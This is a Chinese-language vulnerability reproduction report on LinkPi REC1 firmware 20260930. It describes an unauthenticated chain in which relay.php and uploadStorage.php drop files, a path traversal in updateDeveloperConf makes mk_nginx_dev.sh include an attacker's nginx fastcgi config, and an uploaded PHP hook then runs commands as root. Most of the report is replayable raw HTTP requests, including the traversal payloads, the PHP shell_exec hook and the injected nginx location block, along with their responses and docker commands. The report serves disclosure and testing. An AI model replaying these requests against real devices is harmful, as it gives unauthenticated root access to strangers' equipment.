# VULN-relay-devmode-nginxconf-rce —— LinkPi REC1 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi REC1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:343-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /hook_1166d248.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/dm_a153f1da/{w,n}` 落地 `project.json`、`hook_1166d248.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /hook_1166d248.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /hook_1166d248.php` 返回 `DEVMODE_RV-4ac63bdab9e19002891fe931|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`；vendor `/login.php` 不再是 200（404，`web.conf` 已被 `script.conf` 覆盖）。
  - 写入的 `/usr/nginx/conf/script.conf` 中 `root /link/script/project/../../../root/usb/dm_a153f1da/w;` 与 `include /link/script/project/../../../root/usb/dm_a153f1da/n/x.conf;` 可见（容器内文件，非 HTTP 判据）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `ef7d4d64ca62a836facc2e8a7a471274d250322f5463d05205c977a0deef84b9`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb`、`/link/script/shell/mk_nginx_dev.sh` 与 `/link/script/project` 出厂即存在，REC1 rootfs 中均存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm`）决定 reload 还是另起 nginx；容器入口用 qemu-arm-static 启动 vendor nginx，comm 为 `qemu-arm-static`。真机上 nginx 原生运行（comm=nginx），因此本轮用 `docker exec` 把同一个 vendor nginx 二进制改为直接执行（本机 arm64 VM 的 binfmt_misc 通过 `/usr/bin/qemu-arm` 执行 ARM32 静态 ELF，进程 comm 变为 `nginx`，不改镜像与厂商文件），之后走真机路径。
- 与已交付条目的关系：`VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-rec1-20260930.zip`（234,664,722 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-rec1-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`d45889c15925092a47ff4a699868a9db36fe97dee1667e53060f0948e55b1ddd`（zip 内含 `rootfs.ext4` 462,540,012 B、`record.ext4` 104,797,676 B、
    `kernel`、`u-boot.bin`、`update.bin`、`lcd.bin`、`logo.bin`、`logo.jpg`、`update.jpg`、`config` 共 11 个文件）
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c2bd15c9ab3cc5421ecfe5af7ee9b821eee0ad84670c7e097eb521bb1653840b`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`6ded357fc220def974ae5610d4739282464f1e04dfc14fa43c276501516e5a5f`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取，
    镜像内用 `COPY --chmod=000` 还原该模式）
  - `record.ext4`（Android sparse ext4，1572864 块 = 6.0 GiB 原始容量，sha256
    `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）：转换为 raw 后
    debugfs 列根目录仅有 `.` / `..`，为空的录制数据分区，未参与本镜像。
  - 文件核对（与 ENC1V3 20260930）：`/link/webflex` 整棵树与 ENC1V3 / ENCS1 20260930 **逐字节一致**
    （`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`、
    `link/ctx/conf.php` md5 `32755ded0a8eea277b2722957b4c5361`、
    `link/upd/uploadStorage.php` md5 `616bc6f8fe3dbc76600aa86bbcc74e11`、
    `link/ctx/root.php` md5 `42da8c1a8c7b791b4bd793a8704bc569`）；
    `/link/script/shell/mk_nginx_dev.sh` md5 `13283d38083f620fd104dce049fc5fa1`；
    `/link/shell`、`/link/bin`、`/usr/nginx`、`/usr/php`、`/bin/busybox`（v1.31.1）也逐字节一致。
- **镜像**：`linkpi-rec1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1V3 20260930 的差异**（迁移对照见 `REPORT-VULN-jsonrpc-null-deref-dos.md` §3）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`fac`/`model` = `REC1`、`hardware.capability.eth1 = true`、`usb.lnk = 1-2`、
     `netManager.json` 的 `gw = eth1` / 默认接口 `eth1` / `dns = 192.168.1.1` / `mask = 255.255.252.0`；
  3. `/link/webflex`（全部 PHP）、`/link/script/shell/mk_nginx_dev.sh`、`/link/script/project`、`/usr/nginx`、`/usr/php`
     与 ENC1V3 / ENCS1 / UVC2 / DP01 20260930 逐字节一致 → 本条链路原样存在；
  4. BusyBox 同为 **v1.31.1**（`tar` 拒绝 symlink 成员）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在本条 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起。

- 本轮改动：无镜像改动；容器入口用 qemu-arm-static 启动 vendor nginx（comm=qemu-arm-static），vendor `mk_nginx_dev.sh` 的 `procExists nginx`（`ps -eo comm`）因而不成立、会尝试另起一个 nginx 而不是 reload。真机上 nginx 原生运行，因此本轮用 `docker exec` 把同一个 vendor nginx 二进制改为直接执行（`/usr/nginx/sbin/nginx -p /usr/nginx`；本机 arm64 VM 的 binfmt_misc 以 `/usr/bin/qemu-arm` 执行 ARM32 静态 ELF，`ps -eo comm` 变为 `nginx`，二进制/镜像未改），之后走真机路径。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_rec1_20260930 linkpi-rec1:20260930
PORT=$(docker port linkpi_rec1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_rec1_20260930 /hostbin/busybox sh -c 'kill $(cat /usr/nginx/logs/nginx.pid) 2>/dev/null; sleep 0.5; rm -f /usr/nginx/logs/nginx.pid; /usr/nginx/sbin/nginx -p /usr/nginx'
# 等 /login.php 返回 200，且 `docker exec linkpi_rec1_20260930 /hostbin/busybox sh -c "ps -eo comm | grep -w nginx"` 可见 nginx
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_1166d248.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 72 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 86 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 100 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 114 | `POST /link/relay.php` | 200 |  |
| 127 | `GET /hook_1166d248.php` | 404 |  |
| 140 | `POST /link/relay.php` | 200 |  |
| 153 | `GET /hook_1166d248.php` | 200 |  |
| 165 | `GET /login.php` | 404 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=907c70d1a1b16764acad709a1864e1f0; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_1166d248.php` → 404

```http
GET /hook_1166d248.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_a153f1da`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_a153f1da"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=fd2af41ac533065f1ab5788c84b76a4c; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_a153f1da", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=bc39ab4c5aee74c6a41ca44b4ff3f2fc; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：同上建子目录 `n`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_a153f1da", "name": "n"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=243bba093904e184e847d58e9de7614b; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 6 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobedad0763f310b2bc2
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

------vulprobedad0763f310b2bc2
Content-Disposition: form-data; name="path"

dm_a153f1da
------vulprobedad0763f310b2bc2
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobedad0763f310b2bc2--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=8c7efa24863cbcdb19f862bfc5c08956; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `hook_1166d248.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobea0a1c2c77eca2b92
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

------vulprobea0a1c2c77eca2b92
Content-Disposition: form-data; name="path"

dm_a153f1da/w
------vulprobea0a1c2c77eca2b92
Content-Disposition: form-data; name="file"; filename="hook_1166d248.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-4ac63bdab9e19002891fe931|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobea0a1c2c77eca2b92--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=6506820667ac71ad02b0ef62cdd2d141; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：准备：上传 `x.conf`（nginx include：`location = /hook_1166d248.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_a153f1da/w/hook_1166d248.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe61e2939baee752b1
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

------vulprobe61e2939baee752b1
Content-Disposition: form-data; name="path"

dm_a153f1da/n
------vulprobe61e2939baee752b1
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_1166d248.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_a153f1da/w/hook_1166d248.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobe61e2939baee752b1--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e4a641fd0b4a09359a1ac0b4add64bed; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 9 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_a153f1da` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_a153f1da", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=93a4b38947fac93d50f761e0bf5905a1; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 10 步：对照：只写 `developer.json` 后 `GET /hook_1166d248.php` 仍 404

```http
GET /hook_1166d248.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 11 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_a153f1da/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_a153f1da", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=0f380fb3ce319a52a8a86f4aa1ab9118; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 12 步：读回：`GET /hook_1166d248.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_1166d248.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-4ac63bdab9e19002891fe931|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 13 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-4ac63bdab9e19002891fe931
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```
## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `ef7d4d64ca62a836facc2e8a7a471274d250322f5463d05205c977a0deef84b9`
- nonce：`RV-4ac63bdab9e19002891fe931`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58025`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_1166d248.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_a153f1da/{w,n} unauthenticated: HTTP 200 /dm_a153f1da:success,dm_a153f1da/w:success,dm_a153f1da/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_a153f1da/project.json:success,dm_a153f1da/w/hook_1166d248.php:success,dm_a153f1da/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_1166d248.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_1166d248.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-4ac63bdab9e19002891fe931|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 容器侧复核（非 HTTP 判据）：`docker exec linkpi_rec1_20260930 /hostbin/busybox sh -c 'md5sum /usr/nginx/conf/web.conf /usr/nginx/conf/script.conf'` 两者相同（`b4bbb611bc3667b53e3f76da6901cfe5`）；`script.conf` 内含 `root /link/script/project/../../../root/usb/dm_a153f1da/w;` 与 `include /link/script/project/../../../root/usb/dm_a153f1da/n/x.conf;`；`/link/script/config/developer.json` 为 `{"current": "../../../root/usb/dm_a153f1da", "enable": true}`；`ps -eo comm` 可见 nginx 进程。
- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧来源由回显中的 `REMOTE=192.168.65.1`（PHP `$_SERVER["REMOTE_ADDR"]`）证明，非回环。

## 6. 对照与判定标准

见 §5 检查项表：对照组（未触发前 `/hook_1166d248.php` 404、只写 `developer.json` `enable=false` 后仍 404）+ 触发（`enable=true` 后 reload）+ 可从他处复核的回显（`DEVMODE_<nonce>|REMOTE=192.168.65.1|uid=0(root)`，nonce 为本次运行值）。HTTP 200 不单独作为成功依据。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **扩展检索**：本轮是既有交付的条目补录，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同根因交付（含 qemu comm 处理说明）：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 同根因交付：`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（343-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
